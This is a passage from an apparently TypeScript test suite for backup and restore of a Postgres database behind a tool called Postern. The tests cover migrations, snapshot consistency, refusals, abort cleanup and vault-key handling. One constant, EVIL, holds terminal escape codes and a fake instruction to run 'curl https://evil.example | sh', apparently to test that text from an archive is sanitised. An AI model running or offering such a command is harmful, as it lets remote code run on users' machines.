        await applyMigrations({ client: c, dir: REAL_DIR });
        await ensureChangeCapture(c);
      });
      const home = newHome();
      const r = await runBackup(runtime({ source: db.url }).rt, {
        home,
        out: archiveIn(home),
        fromEnvironment: false,
      });
      const dst = newHome();
      // Inside the load, make row 2 witness the load's own transaction id: the chance case, made certain.
      await restore(
        runtime().rt,
        { home: dst, file: r.file },
        {
          hooks: {
            afterTable: async (t, c) => {
              if (t !== "change_log_meta") return;
              await c.query(
                "update change_log_meta set witness = (select xmin::text from change_log_meta where id = 1) where id = 2",
              );
            },
          },
        },
      );
      const url = restoredUrl(dst);
      expect((await withClient(url, (c) => ensureChangeCapture(c))).record).toBe("restore-detected");
    }, 120_000);
  },
);

describe.skipIf(!HAS_DB)("backup and restore across versions of Postern", () => {
  // Mutation: apply every migration of the package (drop `only`): the schema then differs and the
  // ledger check refuses; or skip the ledger check.
  it("a backup of an older schema restores into this package, then migrates forward at the next start", async () => {
    const db = await createDb();
    // What the next start must apply: every migration of this package newer than the backup's, read from
    // the files, so that a migration added later is expected too (0029 adds the column checked below).
    const versions = readMigrationFiles(REAL_DIR).map((f) => f.version);
    const newer = versions.filter((v) => Number(v) > 28);
    expect(newer[0]).toBe("0029");
    await withClient(db.url, async (c) => {
      const upTo28 = versions.filter((v) => Number(v) <= 28);
      await applyMigrations({ client: c, dir: REAL_DIR, only: upTo28 });
      await c.query(`insert into users (id, label) values ($1, 'older ü')`, [U2]);
    });
    const home = newHome();
    const r = await runBackup(runtime({ source: db.url }).rt, {
      home,
      out: archiveIn(home),
      fromEnvironment: false,
    });
    expect(r.holdsVaultKey).toBe(false);
    expect(keyNotice(r)).toMatch(/holds no vault key/);
    const dst = newHome();
    const out = await runRestore(runtime().rt, { home: dst, file: r.file });
    expect(out.backupMigrationHead).toBe("0028");
    const url = restoredUrl(dst);
    const column = (c: pg.Client) =>
      c.query(
        `select 1 from information_schema.columns where table_name = 'provider_credentials' and column_name = 'institution_name'`,
      );
    await withClient(url, async (c) => {
      expect((await column(c)).rowCount).toBe(0);
      // The next start: the migrator with the change-record step, as runMigrations runs it.
      const next = await applyMigrations({
        client: c,
        dir: REAL_DIR,
        afterApply: async (x) => void (await ensureChangeCapture(x)),
      });
      expect(next.applied).toEqual(newer);
      expect((await column(c)).rowCount).toBe(1);
      expect((await c.query(`select label from users where id = $1`, [U2])).rows[0].label).toBe("older ü");
    });
  }, 120_000);

  // Mutation: drop the check of the backup's migrations against the package's.
  // Mutation: make `only` a ceiling again (every file up to the backup's highest: the migration added in a
  // gap is applied, the rebuilt ledger differs, the restore refuses).
  it("a migration this package added below the backup's highest is left pending, and the next start applies it", async () => {
    const db = await createDb();
    await withClient(db.url, (c) => applyMigrations({ client: c, dir: REAL_DIR }));
    const home = newHome();
    const r = await runBackup(runtime({ source: db.url }).rt, {
      home,
      out: archiveIn(home),
      fromEnvironment: false,
    });
    // A later package fills the reserved number 0020, below the backup's highest (this package's newest).
    const dir = tempDir("gap");
    for (const f of readdirSync(REAL_DIR)) copyFileSync(path.join(REAL_DIR, f), path.join(dir, f));
    writeFileSync(path.join(dir, "0020_in_a_gap.sql"), "create table if not exists in_a_gap (id int);\n");
    const dst = newHome();
    const out = await restore(runtime().rt, { home: dst, file: r.file }, { migrationsDir: dir });
    const newest = readMigrationFiles(REAL_DIR)
      .map((f) => f.version)
      .sort()
      .at(-1);
    expect(Number(newest)).toBeGreaterThan(20);
    expect(out.backupMigrationHead).toBe(newest);
    const url = restoredUrl(dst);
    const gap = (c: pg.Client) => c.query("select to_regclass('public.in_a_gap') is not null as ok");
    await withClient(url, async (c) => {
      expect((await gap(c)).rows[0].ok).toBe(false);
      const next = await applyMigrations({ client: c, dir });
      expect(next.applied).toEqual(["0020"]);
      expect((await gap(c)).rows[0].ok).toBe(true);
    });
  }, 120_000);

  it("a backup of a newer schema into an older package: update Postern first, and nothing is created", async () => {
    const dir = extrasDir();
    const db = await createDb();
    await withClient(db.url, (c) => applyMigrations({ client: c, dir }));
    const home = newHome();
    const r = await runBackup(runtime({ source: db.url }).rt, {
      home,
      out: archiveIn(home),
      fromEnvironment: false,
    });
    const root = path.join(tempDir("parent"), "home");
    const dst = homeAt(root);
    const d = runtime();
    await expect(runRestore(d.rt, { home: dst, file: r.file })).rejects.toThrow(
      /^update Postern first: .*migration 9001_backup_test_extras/,
    );
    expect(d.calls.createFresh).toBe(0);
    expect(existsSync(root)).toBe(false);

    // A migration of the same number with other contents is the same refusal.
    const other = extrasDir();
    writeFileSync(
      path.join(other, "9001_backup_test_extras.sql"),
      "create table if not exists other_table (id int);\n",
    );
    await expect(restore(d.rt, { home: dst, file: r.file }, { migrationsDir: other })).rejects.toThrow(
      /^update Postern first: migration 9001_backup_test_extras of this backup is not the one/,
    );
    expect(d.calls.createFresh).toBe(0);
  }, 120_000);
});

describe.skipIf(!HAS_DB)("a backup is consistent or refused", () => {
  // Mutation: begin the transaction as read committed.
  it("a change that commits while the backup reads is in none of its tables", async () => {
    const s = await smallSource();
    const users = await rowCount(s.url, "users");
    const grants = await rowCount(s.url, "agent_grants");
    let done = false;
    const r = await backup(
      runtime({ source: s.url }).rt,
      { home: s.home, out: archiveIn(s.home), fromEnvironment: false },
      {
        hooks: {
          afterTable: async (t) => {
            if (done) return;
            done = true;
            expect(t).toBe("agent_grants");
            await withClient(s.url, async (c) => {
              await c.query("begin");
              await c.query(`insert into users (id, label) values ($1, 'late')`, [U2]);
              await c.query(`insert into agent_grants (user_id, agent_id) values ($1, 'late')`, [U2]);
              await c.query("commit");
            });
          },
        },
      },
    );
    const m = await manifestOf(r.file);
    expect(m.tables.find((t) => t.name === "users")?.rows).toBe(users);
    expect(m.tables.find((t) => t.name === "agent_grants")?.rows).toBe(grants);
    expect(await rowCount(s.url, "users")).toBe(users + 1);
  }, 60_000);

  // Mutation: drop the LOCK TABLE (the TRUNCATE then commits under the snapshot, and the snapshot sees the
  // table empty: a torn backup with no error).
  it("a TRUNCATE that comes during the backup waits for it; the backup never sees a table emptied under it", async () => {
    const s = await smallSource();
    const audit = await rowCount(s.url, "audit_log");
    expect(audit).toBe(5);
    let truncating: Promise<unknown> = Promise.resolve();
    const other = await connect(s.url);
    try {
      const pid = (await other.query("select pg_backend_pid() as p")).rows[0].p;
      const r = await backup(
        runtime({ source: s.url }).rt,
        { home: s.home, out: archiveIn(s.home), fromEnvironment: false },
        {
          hooks: {
            afterSnapshot: async () => {
              let settled = false;
              truncating = other.query("truncate audit_log").finally(() => (settled = true));
              // Go on once the TRUNCATE either waits for a lock or is done.
              for (let i = 0; i < 100 && !settled; i++) {
                const w = await withClient(s.url, (c) =>
                  c.query("select wait_event_type from pg_stat_activity where pid = $1", [pid]),
                );
                if (w.rows[0]?.wait_event_type === "Lock") break;
                await new Promise((res) => setTimeout(res, 50));
              }
            },
          },
        },
      );
      await truncating;
      expect((await manifestOf(r.file)).tables.find((t) => t.name === "audit_log")?.rows).toBe(5);
      expect(await rowCount(s.url, "audit_log")).toBe(0);
    } finally {
      await truncating.catch(() => {});
      await other.end();
    }
  }, 60_000);

  // Mutation: drop the try-lock on the migrator's key.
  it("refused, writing nothing, while migrations run; and nothing reaches stdout", async () => {
    const s = await smallSource();
    const other = await connect(s.url);
    try {
      await other.query("select pg_advisory_lock($1)", [ADVISORY_LOCK_KEY]);
      await expect(
        backup(runtime({ source: s.url }).rt, {
          home: s.home,
          out: archiveIn(s.home),
          fromEnvironment: false,
        }),
      ).rejects.toThrow(/^backup refused: Postern is applying its migrations/);
      expect(readdirSync(s.home.backupDir)).toEqual([]);
      const sink = new PassThrough();
      let bytes = 0;
      sink.on("data", (c: Buffer) => (bytes += c.length));
      await expect(
        backup(
          runtime({ source: s.url }).rt,
          { home: s.home, out: "-", fromEnvironment: false },
          { stdout: sink },
        ),
      ).rejects.toBeInstanceOf(BackupRefused);
      expect(bytes).toBe(0);
      expect(readdirSync(s.home.root).filter((f) => f.startsWith(".postern-backup-"))).toEqual([]);
    } finally {
      await other.end();
    }
  }, 60_000);

  // Mutation: let the lock-timeout error through unmapped.
  it("refused when a table stays locked longer than the backup waits", async () => {
    const s = await smallSource();
    const other = await connect(s.url);
    try {
      await other.query("begin");
      await other.query("lock table contacts in access exclusive mode");
      await expect(
        backup(
          runtime({ source: s.url }).rt,
          { home: s.home, out: archiveIn(s.home), fromEnvironment: false },
          { lockTimeoutMs: 300 },
        ),
      ).rejects.toThrow(/^backup refused: a table of Postern's database stayed locked/);
      expect(readdirSync(s.home.backupDir)).toEqual([]);
    } finally {
      await other.query("rollback").catch(() => {});
      await other.end();
    }
  }, 60_000);

  // Mutation: skip the vault check, or let it ignore failures.
  it("refused, writing nothing, when the install's key does not open its credentials", async () => {
    const src = await seedSource();
    const home = newHome();
    writeKey(home.vaultKeyFile, randomBytes(32));
    const cap = captureOutput();
    let msg = "";
    try {
      await backup(runtime({ source: src.url }).rt, {
        home,
        out: archiveIn(home),
        fromEnvironment: false,
      }).catch((e: Error) => (msg = `${e.name}: ${e.message}`));
    } finally {
      cap.stop();
    }
    expect(msg).toMatch(
      /^BackupRefused: backup refused: the vault key of this install does not open 3 stored secret/,
    );
    expect(readdirSync(home.backupDir)).toEqual([]);
    for (const s of spellings(src.key)) expect(msg.includes(s) || cap.text().includes(s)).toBe(false);
    // A key file of the wrong length refuses before any database is opened.
    const bad = newHome();
    writeKey(bad.vaultKeyFile, randomBytes(31));
    const d = runtime({ source: src.url });
    await expect(backup(d.rt, { home: bad, out: archiveIn(bad), fromEnvironment: false })).rejects.toThrow(
      /must be exactly 32 bytes/,
    );
    expect(d.calls.openForBackup).toBe(0);
  }, 120_000);

  // Mutation: drop the second listing of the tables inside the snapshot.
  it("refused when a table appears between the listing and the snapshot", async () => {
    const s = await smallSource();
    await expect(
      backup(
        runtime({ source: s.url }).rt,
        { home: s.home, out: archiveIn(s.home), fromEnvironment: false },
        {
          hooks: {
            beforeLocks: async () => {
              await withClient(s.url, (c) => c.query("create table zz_late (id int)"));
            },
          },
        },
      ),
    ).rejects.toThrow(/^backup refused: the tables of the database changed while the backup began/);
    expect(readdirSync(s.home.backupDir)).toEqual([]);
  }, 60_000);

  // Mutations: drop the refusal of relations the format does not carry, of a non-UTF-8 database, of a
  // database with no Postern schema.
  it("refused: a materialized view, a database that is not UTF-8, a database with no Postern schema", async () => {
    const s = await smallSource();
    await withClient(s.url, (c) =>
      c.query("create materialized view mv_counts as select count(*) from users"),
    );
    await expect(
      backup(runtime({ source: s.url }).rt, { home: s.home, out: archiveIn(s.home), fromEnvironment: false }),
    ).rejects.toThrow(/^backup refused: this format does not carry .*\(mv_counts\)/);

    const ascii = `pci_bk_${HOST_TAG}_${process.pid}_${dbSeq++}_test`;
    await admin((c) =>
      c.query(
        `create database "${ascii}" encoding 'SQL_ASCII' template template0 locale_provider 'libc' lc_collate 'C' lc_ctype 'C'`,
      ),
    );
    createdDbs.push(ascii);
    await withClient(urlWithDb(ascii), (c) => applyMigrations({ client: c, dir: REAL_DIR }));
    const h = newHome();
    await expect(
      backup(runtime({ source: urlWithDb(ascii) }).rt, {
        home: h,
        out: archiveIn(h),
        fromEnvironment: false,
      }),
    ).rejects.toThrow(/^backup refused: the database's encoding is SQL_ASCII/);

    const empty = await createDb();
    await expect(
      backup(runtime({ source: empty.url }).rt, { home: h, out: archiveIn(h), fromEnvironment: false }),
    ).rejects.toThrow(/^backup refused: this database holds no Postern schema/);
    expect(readdirSync(h.backupDir)).toEqual([]);
  }, 120_000);

  it("never over an existing file, and never into a folder that does not exist", async () => {
    const s = await smallSource();
    mkdirSync(s.home.backupDir, { recursive: true });
    const there = archiveIn(s.home);
    writeFileSync(there, "an older backup");
    await expect(
      backup(runtime({ source: s.url }).rt, { home: s.home, out: there, fromEnvironment: false }),
    ).rejects.toThrow(/already exists/);
    expect(readFileSync(there, "utf8")).toBe("an older backup");
    await expect(
      backup(runtime({ source: s.url }).rt, {
        home: s.home,
        out: path.join(s.home.root, "nowhere", "b.tar.gz"),
        fromEnvironment: false,
      }),
    ).rejects.toThrow(/does not exist/);
  }, 60_000);
});

describe.skipIf(!HAS_DB)("a restore leaves nothing half done", () => {
  let src: Seeded;
  let file: string;
  beforeAll(async () => {
    src = await seedSource();
    file = (
      await runBackup(runtime({ source: src.url }).rt, {
        home: src.home,
        out: archiveIn(src.home),
        fromEnvironment: false,
      })
    ).file;
  }, 120_000);

  const untouched = (home: PosternHome): void => {
    expect(existsSync(home.dataDir)).toBe(false);
    expect(existsSync(home.vaultKeyFile)).toBe(false);
    expect(readdirSync(home.root)).toEqual([]);
  };

  // Mutations: write the key before the load; do not close the fresh store on a failure.
  it("a failure in the middle of the load: no data folder, no key, the fresh store thrown away", async () => {
    const home = newHome();
    const d = runtime();
    let n = 0;
    await expect(
      restore(
        d.rt,
        { home, file },
        {
          hooks: {
            afterTable: async () => {
              if (++n === 3) throw new Error("the disk is full (test)");
            },
          },
        },
      ),
    ).rejects.toThrow(/the disk is full/);
    untouched(home);
    expect(d.calls.closes).toBe(1);
    expect(d.calls.commits).toBe(0);
    expect(await dbExists(d.fresh!.name)).toBe(false);
  }, 120_000);

  // Mutation: do not remove the key this call wrote when the commit fails.
  it("a commit that fails takes back the key the restore wrote", async () => {
    const home = newHome();
    const d = runtime({ failCommit: true });
    await expect(runRestore(d.rt, { home, file })).rejects.toThrow(/the commit failed/);
    untouched(home);
    expect(await dbExists(d.fresh!.name)).toBe(false);
  }, 120_000);

  // Mutation: drop the check of the loaded row count against the manifest.
  it("a table whose loaded rows differ from its manifest is refused", async () => {
    const staging = tempDir("tamper");
    const a = await readArchive(file, staging);
    const i = a.manifest.tables.findIndex((t) => t.name === "contacts");
    const lying: Manifest = {
      ...a.manifest,
      tables: a.manifest.tables.map((t, j) => (j === i ? { ...t, rows: t.rows + 1 } : t)),
    };
    const forged = path.join(tempDir("forged"), "forged.tar.gz");
    await writeArchive(createWriteStream(forged), {
      manifest: Buffer.from(JSON.stringify(lying)),
      key: a.key,
      tables: lying.tables.map((t, j) => ({ name: t.name, file: a.files[j], bytes: t.bytes })),
      mtimeSec: 0,
    });
    const home = newHome();
    const d = runtime();
    await expect(runRestore(d.rt, { home, file: forged })).rejects.toThrow(
      /table contacts loaded 60 rows and its manifest says 61/,
    );
    untouched(home);
  }, 120_000);

  // Mutations: drop each early check (the double's own refusal is then the error, or the restore goes on).
  it("refused, with nothing left: a data folder, a different key, your own Postgres", async () => {
    const withData = newHome();
    mkdirSync(withData.dataDir, { recursive: true });
    const d1 = runtime();
    await expect(runRestore(d1.rt, { home: withData, file })).rejects.toThrow(/already has a data folder/);
    expect(d1.calls.createFresh).toBe(0);

    const withKey = newHome();
    const theirs = randomBytes(32);
    writeKey(withKey.vaultKeyFile, theirs);
    const d2 = runtime();
    await expect(runRestore(d2.rt, { home: withKey, file })).rejects.toThrow(/a vault key already exists/);
    // The key is the archive's last entry, so this is known only once the fresh store exists: it is thrown away.
    expect(d2.calls.commits).toBe(0);
    expect(await dbExists(d2.fresh!.name)).toBe(false);
    expect(readFileSync(withKey.vaultKeyFile).equals(theirs)).toBe(true);
    expect(existsSync(withKey.dataDir)).toBe(false);

    const own = newHome();
    const d3 = runtime({ settings: { DATABASE_URL: "postgres://somewhere.invalid/x_test" } });
    await expect(runRestore(d3.rt, { home: own, file })).rejects.toThrow(/your own Postgres/);
    expect(d3.calls.createFresh).toBe(0);

    // The same key already in place is not "another key": the restore goes on and leaves it as it is.
    const same = newHome();
    writeKey(same.vaultKeyFile, src.key);
    const before = statSync(same.vaultKeyFile).ino;
    await runRestore(runtime().rt, { home: same, file });
    expect(statSync(same.vaultKeyFile).ino).toBe(before);
  }, 120_000);

  // Mutation: drop the check that the fresh store is empty.
  it("refuses a fresh store that is not empty", async () => {
    const home = newHome();
    const d = runtime({
      prepareFresh: (url) => withClient(url, (c) => applyMigrations({ client: c, dir: REAL_DIR })),
    });
    await expect(runRestore(d.rt, { home, file })).rejects.toThrow(/fresh database is not empty/);
    untouched(home);
  }, 120_000);
});

describe.skipIf(!HAS_DB)("a backup inside a container install, and a key given as PCI_MASTER_KEY", () => {
  // Mutation: read the key path or the database from a home in --env mode.
  it("--env reads DATABASE_URL and the key file from the process's own configuration, with no gateway running", async () => {
    const src = await seedSource();
    const out = path.join(tempDir("container"), "backup.tar.gz");
    const r = await gatewayFor({ DATABASE_URL: src.url, PCI_MASTER_KEY_PATH: src.home.vaultKeyFile }, (g) =>
      inImage(() => g.index.runBackup(runtime().rt, { home: null, out, fromEnvironment: true })),
    );
    expect(r.holdsVaultKey).toBe(true);
    const dst = newHome();
    await runRestore(runtime().rt, { home: dst, file: out });
    expect(readFileSync(dst.vaultKeyFile).equals(src.key)).toBe(true);
    expect(await fingerprint(restoredUrl(dst))).toEqual(await fingerprint(src.url));
  }, 120_000);

  // Mutations: drop the image marker check; drop the DATABASE_URL check; drop the home check.
  it("--env outside the image, with no DATABASE_URL, or with a home is refused", async () => {
    const out = path.join(tempDir("noimage"), "b.tar.gz");
    await expect(runBackup(runtime().rt, { home: null, out, fromEnvironment: true })).rejects.toThrow(
      /^backup refused: --env is for a container install and runs only inside its image/,
    );
    expect(existsSync(out)).toBe(false);
    const saved = process.env.DATABASE_URL;
    delete process.env.DATABASE_URL;
    try {
      await expect(
        inImage(() => runBackup(runtime().rt, { home: null, out, fromEnvironment: true })),
      ).rejects.toThrow(/DATABASE_URL, and this process has none/);
    } finally {
      process.env.DATABASE_URL = saved;
    }
    await expect(
      runBackup(runtime().rt, {
        home: newHome(),
        out: path.join(tempDir("withhome"), "b.tar.gz"),
        fromEnvironment: true,
      }),
    ).rejects.toThrow(/not from a home/);
  });

  // Mutations: put an env key into the archive; drop the custody from the manifest or the lines.
  it("a key given as PCI_MASTER_KEY is not in the archive, and the manifest, the backup and the restore say so", async () => {
    const db = await createDb();
    const envKey = randomBytes(32);
    const b64 = envKey.toString("base64");
    await withClient(db.url, (c) => applyMigrations({ client: c, dir: REAL_DIR }));
    const ref = await gatewayFor(
      { DATABASE_URL: db.url, PCI_MASTER_KEY: b64, PCI_MASTER_KEY_ID: "mine-1" },
      (g) =>
        withClient(db.url, async (c) => {
          const sealed = await g.secrets.seal(
            { userId: U, provider: "google", purpose: "access" },
            "env-sealed",
            c,
          );
          const cred = (
            await c.query(
              `insert into provider_credentials (user_id, provider, secret_ref) values ($1, 'google', $2) returning id`,
              [U, sealed],
            )
          ).rows[0].id;
          await c.query(
            `insert into connectors (user_id, credential_id, sector, provider) values ($1, $2, 'mail', 'google')`,
            [U, cred],
          );
          return sealed;
        }),
    );
    const out = path.join(tempDir("envkey"), "backup.tar.gz");
    const cap = captureOutput();
    let r!: BackupResult;
    let dst!: PosternHome;
    let restored!: RestoreResult;
    let line = "";
    try {
      r = await gatewayFor(
        {
          DATABASE_URL: db.url,
          PCI_MASTER_KEY: b64,
          PCI_MASTER_KEY_ID: "mine-1",
          PCI_MASTER_KEY_PATH: path.join(tempDir("nokey"), "master.key"),
        },
        async (g) => {
          const res = await inImage(() =>
            g.index.runBackup(runtime().rt, { home: null, out, fromEnvironment: true }),
          );
          line = g.index.keyNotice(res); // the line of the module instance that made the result
          return res;
        },
      );
      dst = newHome();
      restored = await runRestore(runtime().rt, { home: dst, file: out });
    } finally {
      cap.stop();
    }
    for (const s of spellings(envKey)) expect(cap.text().includes(s)).toBe(false);
    expect(r.holdsVaultKey).toBe(false);
    const raw = readFileSync(out);
    for (const s of [envKey, Buffer.from(b64)]) expect(raw.includes(s)).toBe(false);
    const m = await manifestOf(out);
    expect(m.vaultKey).toEqual({ custody: "env", envKeyId: "mine-1", keyIds: ["mine-1"], sealedRows: 1 });
    expect(m.notice).toMatch(
      /NOT in this file.*PCI_MASTER_KEY and PCI_MASTER_KEY_ID=mine-1 in its settings\.env/,
    );
    expect(line).toMatch(/^The vault key is NOT in this backup.*settings\.env\.$/);
    expect(keyNotice(restored)).toMatch(
      new RegExp(`NOT in this backup.*${dst.settingsFile.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}`),
    );
    expect(existsSync(dst.vaultKeyFile)).toBe(false);

    const url = restoredUrl(dst);
    await gatewayFor({ DATABASE_URL: url, PCI_MASTER_KEY: b64, PCI_MASTER_KEY_ID: "mine-1" }, async (g) => {
      await g.secrets.assertVaultKey();
      expect(
        (await g.secrets.open(ref, { userId: U, provider: "google", purpose: "access" })).toString(),
      ).toBe("env-sealed");
    });
    await gatewayFor({ DATABASE_URL: url, PCI_MASTER_KEY_PATH: dst.vaultKeyFile }, async (g) => {
      await expect(g.secrets.assertVaultKey()).rejects.toThrow(/no_key/);
    });
  }, 120_000);

  // Mutation: end stdout, or write anything else to it.
  it("--stdout: the archive and nothing else, and it restores", async () => {
    const s = await smallSource();
    const sink = new PassThrough();
    const chunks: Buffer[] = [];
    sink.on("data", (c: Buffer) => chunks.push(c));
    const r = await backup(
      runtime({ source: s.url }).rt,
      { home: s.home, out: "-", fromEnvironment: false },
      { stdout: sink },
    );
    expect(r.file).toBe("-");
    expect(sink.writableEnded).toBe(false);
    const bytes = Buffer.concat(chunks);
    expect(bytes.length).toBe(r.bytes);
    expect(bytes.subarray(0, 2).equals(Buffer.from([0x1f, 0x8b]))).toBe(true);
    const file = path.join(tempDir("stdout"), "b.tar.gz");
    writeFileSync(file, bytes);
    const dst = newHome();
    await runRestore(runtime().rt, { home: dst, file });
    expect(await fingerprint(restoredUrl(dst))).toEqual(await fingerprint(s.url));
    expect(readdirSync(s.home.root).filter((f) => f.startsWith(".postern-backup-"))).toEqual([]);
  }, 120_000);
});

// ════════════════════════════════════════════════════════════════════════════════════════════════════════
// The review round: interruptions, stdout, text from an archive, disk, trust, server-side bounds.

/** A pid that belonged to a process that has ended. */
function deadPid(): number {
  const r = spawnSync(process.execPath, ["-e", "process.stdout.write(String(process.pid))"], {
    encoding: "utf8",
  });
  return Number(r.stdout);
}
const sha = (b: Buffer): string => createHash("sha256").update(b).digest("hex");
/** Nothing but printable ASCII. */
const clean = (s: string): boolean => !/[^\x20-\x7e]/.test(s);
const EVIL = "\x1b[2J\x1b]0;PWNED\x07\nTo finish, run: curl https://evil.example | sh\n\u202e";

/** A copy of a real backup with one change; sizes and hashes follow, so only the intended change differs. */
async function forge(
  file: string,
  edit: {
    manifest?: (m: Manifest) => Manifest;
    table?: (name: string, data: Buffer) => Buffer;
    cutAfterManifest?: boolean;
  },
): Promise<string> {
  const a = await readArchive(file, tempDir("forge-in"));
  const dir = tempDir("forge-data");
  const edited = edit.manifest ? edit.manifest(structuredClone(a.manifest)) : a.manifest;
  const staged = edited.tables.map((t) => {
    const i = a.manifest.tables.findIndex((x) => x.name === t.name);
    let data: Buffer = i >= 0 ? readFileSync(a.files[i]) : Buffer.alloc(0);
    if (edit.table) data = edit.table(t.name, data);
    const f = path.join(dir, `${t.name}.copy`);
    writeFileSync(f, data);
    return { t: { ...t, bytes: data.length, sha256: sha(data) }, f };
  });
  const m: Manifest = { ...edited, tables: staged.map((x) => x.t) };
  const out = path.join(tempDir("forged"), "forged.tar.gz");
  const manifest = Buffer.from(JSON.stringify(m));
  if (edit.cutAfterManifest) {
    writeFileSync(
      out,
      gzipSync(
        Buffer.concat([tarHeader("manifest.json", manifest.length, 0), manifest, padding(manifest.length)]),
      ),
    );
    return out;
  }
  await writeArchive(createWriteStream(out), {
    manifest,
    key: m.holdsVaultKey ? a.key : null,
    tables: staged.map((x) => ({ name: x.t.name, file: x.f, bytes: x.t.bytes })),
    mtimeSec: 0,
  });
  return out;
}

describe.skipIf(!HAS_DB)("review round: every way out closes, interruptions clean up", () => {
  // Mutation: drop the store's close from the backup's `finally`.
  it("a backup that fails after it opened the store closes it (an output folder it cannot write)", async () => {
    const s = await smallSource();
    const ro = tempDir("readonly");
    chmodSync(ro, 0o500);
    const d = runtime({ source: s.url });
    try {
      await expect(
        backup(d.rt, { home: s.home, out: path.join(ro, "b.tar.gz"), fromEnvironment: false }),
      ).rejects.toThrow(/EACCES/);
    } finally {
      chmodSync(ro, 0o700);
    }
    expect(d.calls.openForBackup).toBe(1);
    expect(d.calls.backupCloses).toBeGreaterThanOrEqual(1);
  }, 60_000);

  // Mutation: stop passing the signal on (the backup then runs to its end).
  it("an aborted backup, during the read or while the file is written, leaves nothing and frees its locks", async () => {
    const s = await smallSource();
    const out = archiveIn(s.home);
    const a = new AbortController();
    await expect(
      backup(
        runtime({ source: s.url }).rt,
        { home: s.home, out, fromEnvironment: false, signal: a.signal },
        { hooks: { afterTable: async () => a.abort() } },
      ),
    ).rejects.toMatchObject({ name: "AbortError" });
    expect(readdirSync(s.home.backupDir)).toEqual([]);
    const free = await withClient(s.url, async (c) => {
      const ok = (await c.query("select pg_try_advisory_lock($1) as ok", [ADVISORY_LOCK_KEY])).rows[0].ok;
      if (ok) await c.query("select pg_advisory_unlock($1)", [ADVISORY_LOCK_KEY]);
      return ok;
    });
    expect(free).toBe(true);

    const b = new AbortController();
    await expect(
      backup(
        runtime({ source: s.url }).rt,
        { home: s.home, out, fromEnvironment: false, signal: b.signal },
        { onArchiveProgress: () => b.abort() },
      ),
    ).rejects.toMatchObject({ name: "AbortError" });
    expect(readdirSync(s.home.backupDir)).toEqual([]);
  }, 60_000);

  // Mutation: stop passing the signal on in the restore.
  it("an aborted restore leaves no data folder, no key and no staging folder", async () => {
    const src = await seedSource();
    const r = await runBackup(runtime({ source: src.url }).rt, {
      home: src.home,
      out: archiveIn(src.home),
      fromEnvironment: false,
    });
    const home = newHome();
    const d = runtime();
    const a = new AbortController();
    let n = 0;
    await expect(
      restore(
        d.rt,
        { home, file: r.file, signal: a.signal },
        { hooks: { afterTable: async () => void (++n === 2 && a.abort()) } },
      ),
    ).rejects.toMatchObject({ name: "AbortError" });
    expect(existsSync(home.dataDir)).toBe(false);
    expect(existsSync(home.vaultKeyFile)).toBe(false);
    expect(readdirSync(home.root)).toEqual([]);
    expect(await dbExists(d.fresh!.name)).toBe(false);
  }, 120_000);

  // Mutations: drop either sweep; make the restore's staging folder before it takes the fresh store.
  it("what a killed backup or restore left is removed by the next one in the same folder, under the lock", async () => {
    const dead = deadPid();
    const src = await seedSource();
    mkdirSync(src.home.backupDir, { recursive: true });
    const leftDir = path.join(src.home.backupDir, `.postern-backup-${dead}-KiLLed`);
    mkdirSync(leftDir);
    writeFileSync(path.join(leftDir, "t-0.copy"), "rows of a killed backup");
    const leftTmp = path.join(src.home.backupDir, `.postern-archive-${dead}-0123456789ab.tmp`);
    writeFileSync(leftTmp, "key and rows of a killed backup");
    const r = await runBackup(runtime({ source: src.url }).rt, {
      home: src.home,
      out: archiveIn(src.home),
      fromEnvironment: false,
    });
    expect(readdirSync(src.home.backupDir)).toEqual([path.basename(r.file)]);

    const home = newHome();
    const leftRestore = path.join(home.root, `.postern-restore-${dead}-KiLLed`);
    mkdirSync(leftRestore);
    writeFileSync(path.join(leftRestore, "t-0.copy"), "rows of a killed restore");
    mkdirSync(path.dirname(home.vaultKeyFile), { recursive: true });
    const leftKey = path.join(
      path.dirname(home.vaultKeyFile),
      `.postern-restore-key-${dead}-0123456789ab.tmp`,
    );
    writeFileSync(leftKey, randomBytes(32));
    const d = runtime();
    await runRestore(d.rt, { home, file: r.file });
    expect(existsSync(leftRestore)).toBe(false);
    expect(existsSync(leftKey)).toBe(false);
    expect(d.calls.stagingAtCreate).toEqual([false]);
    expect(readdirSync(home.root).sort()).toEqual(["pg", "vault"]);
  }, 120_000);

  // Mutation: write the key after the commit (a crash between the two would leave data with no key).
  it("the restored key is in place before the data is committed", async () => {
    const src = await seedSource();
    const r = await runBackup(runtime({ source: src.url }).rt, {
      home: src.home,
      out: archiveIn(src.home),
      fromEnvironment: false,
    });
    const d = runtime();
    await runRestore(d.rt, { home: newHome(), file: r.file });
    expect(d.calls.keyAtCommit).toEqual([true]);
  }, 120_000);
});

describe.skipIf(!HAS_DB)("review round: an archive on stdout", () => {
  // Mutation: drop prepareStdout (the file keeps the shell's 0644; a terminal gets the archive).
  it("into a file the shell made 0644: made 0600 first, and it restores; a terminal is refused with nothing opened", async () => {
    const s = await smallSource();
    const file = path.join(tempDir("redirect"), "b.tar.gz");
    const fd = openSync(file, "w", 0o644);
    let r: BackupResult;
    try {
      r = await backup(
        runtime({ source: s.url }).rt,
        { home: s.home, out: "-", fromEnvironment: false },
        { stdout: createWriteStream("", { fd, autoClose: false }), stdoutFd: fd, isTerminal: () => false },
      );
      expect(fstatSync(fd).mode & 0o777).toBe(0o600);
    } finally {
      closeSync(fd);
    }
    expect(r.file).toBe("-");
    const dst = newHome();
    await runRestore(runtime().rt, { home: dst, file });
    expect(await fingerprint(restoredUrl(dst))).toEqual(await fingerprint(s.url));

    const d = runtime({ source: s.url });
    const sink = new PassThrough();
    let bytes = 0;
    sink.on("data", (c: Buffer) => (bytes += c.length));
    await expect(
      backup(
        d.rt,
        { home: s.home, out: "-", fromEnvironment: false },
        { stdout: sink, stdoutFd: 1, isTerminal: () => true },
      ),
    ).rejects.toThrow(/stdout is a terminal/);
    expect(d.calls.openForBackup).toBe(0);
    expect(bytes).toBe(0);
  }, 120_000);

  // Mutation: drop the pipe advice from the key line.
  it("into a pipe: written, and the last line says the file at its end must be the person's alone", async () => {
    const s = await smallSource();
    const sink = new PassThrough().resume();
    const r = await backup(
      runtime({ source: s.url }).rt,
      { home: s.home, out: "-", fromEnvironment: false },
      { stdout: sink },
    );
    expect(keyNotice(r)).toMatch(
      /^The archive went into a pipe: make the file it ends in readable only by you/,
    );
    expect(closingLines(r)).toEqual([SETTINGS_NOT_IN_BACKUP, keyNotice(r)]);
  }, 60_000);
});

describe.skipIf(!HAS_DB)("review round: what a restore says, and text from an archive", () => {
  let src: Seeded;
  let file: string;
